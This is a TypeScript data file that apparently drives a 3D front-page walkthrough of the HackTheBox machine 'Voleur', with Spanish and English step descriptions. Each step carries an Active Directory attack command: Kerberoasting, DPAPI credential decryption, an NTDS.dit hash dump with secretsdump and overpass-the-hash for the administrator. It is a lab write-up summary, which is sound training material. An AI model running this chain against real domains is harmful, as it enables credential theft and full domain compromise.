// La máquina que se recorre en 3D en la portada, paso a paso. Para cambiarla: pon el nombre de su fichero en
// «writeup» y escribe sus pasos. «objeto» es el dibujo que forman las partículas (src/scripts/objetos.ts):
// ticket, tabla, diana, terminal, usuario, candado, llave, disco, almohadilla o corona.
type Texto = { es: string; en: string };

export interface Paso {
  objeto: 'ticket' | 'tabla' | 'diana' | 'terminal' | 'usuario' | 'candado' | 'llave' | 'disco' | 'almohadilla' | 'corona';
  nombre: Texto;
  texto: Texto;
  comando: string;
}

export const recorrido: { writeup: string; maquina: string; plataforma: string; final: string; pasos: Paso[] } = {
  writeup: 'voleur',
  maquina: 'Voleur',
  plataforma: 'HackTheBox',
  final: 'SYSTEM',
  pasos: [
    {
      objeto: 'ticket',
      nombre: { es: 'Autenticación Kerberos', en: 'Kerberos authentication' },
      texto: {
        es: 'NTLM está desactivado. Con las credenciales de ryan.naylor se pide un ticket.',
        en: 'NTLM is disabled. The credentials for ryan.naylor get us a ticket.',
      },
      comando: 'impacket-getTGT voleur.htb/ryan.naylor -dc-ip 10.129.4.56',
    },
    {
      objeto: 'tabla',
      nombre: { es: 'Crackeo de Excel', en: 'Cracking an Excel file' },
      texto: {
        es: 'En un recurso SMB hay un Excel protegido. Su contraseña se rompe sin conexión.',
        en: 'An SMB share holds a protected Excel file. Its password is cracked offline.',
      },
      comando: 'office2john Access_Review.xlsx',
    },
    {
      objeto: 'diana',
      nombre: { es: 'Kerberoasting dirigido', en: 'Targeted Kerberoasting' },
      texto: {
        es: 'svc_ldap puede escribir el SPN de svc_winrm, y eso basta para obtener su hash.',
        en: 'svc_ldap can write the SPN of svc_winrm, which is enough to get its hash.',
      },
      comando: 'python3 targetedKerberoast.py --request-user svc_winrm -d voleur.htb -u svc_ldap',
    },
    {
      objeto: 'terminal',
      nombre: { es: 'WinRM', en: 'WinRM' },
      texto: { es: 'Primera sesión dentro del controlador de dominio.', en: 'First session inside the domain controller.' },
      comando: 'evil-winrm -i dc.voleur.htb -r voleur.htb',
    },
    {
      objeto: 'usuario',
      nombre: { es: 'Usuario borrado', en: 'Deleted user' },
      texto: {
        es: 'todd.wolfe ya no existía. Se restaura, y vuelve con su acceso.',
        en: 'todd.wolfe no longer existed. Once restored, the account gets its access back.',
      },
      comando: "Restore-ADObject -Identity '1c6b1deb-c372-4cbb-87b1-15031de169db'",
    },
    {
      objeto: 'candado',
      nombre: { es: 'DPAPI', en: 'DPAPI' },
      texto: {
        es: 'Sus credenciales guardadas se descifran y revelan una cuenta con más privilegios.',
        en: 'Its saved credentials are decrypted and reveal an account with more privileges.',
      },
      comando: 'impacket-dpapi credential -file 772275FAD58525253490A9B0039791D3',
    },
    {
      objeto: 'llave',
      nombre: { es: 'Clave SSH', en: 'SSH key' },
      texto: {
        es: 'Una clave privada abre el subsistema Linux, en el puerto 2222.',
        en: 'A private key opens the Linux subsystem on port 2222.',
      },
      comando: 'ssh -i id_rsa svc_backup@10.129.4.56 -p 2222',
    },
    {
      objeto: 'disco',
      nombre: { es: 'NTDS.dit offline', en: 'Offline NTDS.dit' },
      texto: {
        es: 'En las copias de seguridad está la base de datos del dominio, con todos sus hashes.',
        en: 'The backups hold the domain database, with every hash in it.',
      },
      comando: 'impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL',
    },
    {
      objeto: 'almohadilla',
      nombre: { es: 'Overpass-the-Hash', en: 'Overpass-the-Hash' },
      texto: {
        es: 'El hash del administrador sirve para pedir un ticket en su nombre.',
        en: "The administrator's hash is enough to request a ticket in their name.",
      },
      comando: 'impacket-getTGT voleur.htb/Administrator -hashes <hash>',
    },
  ],
};
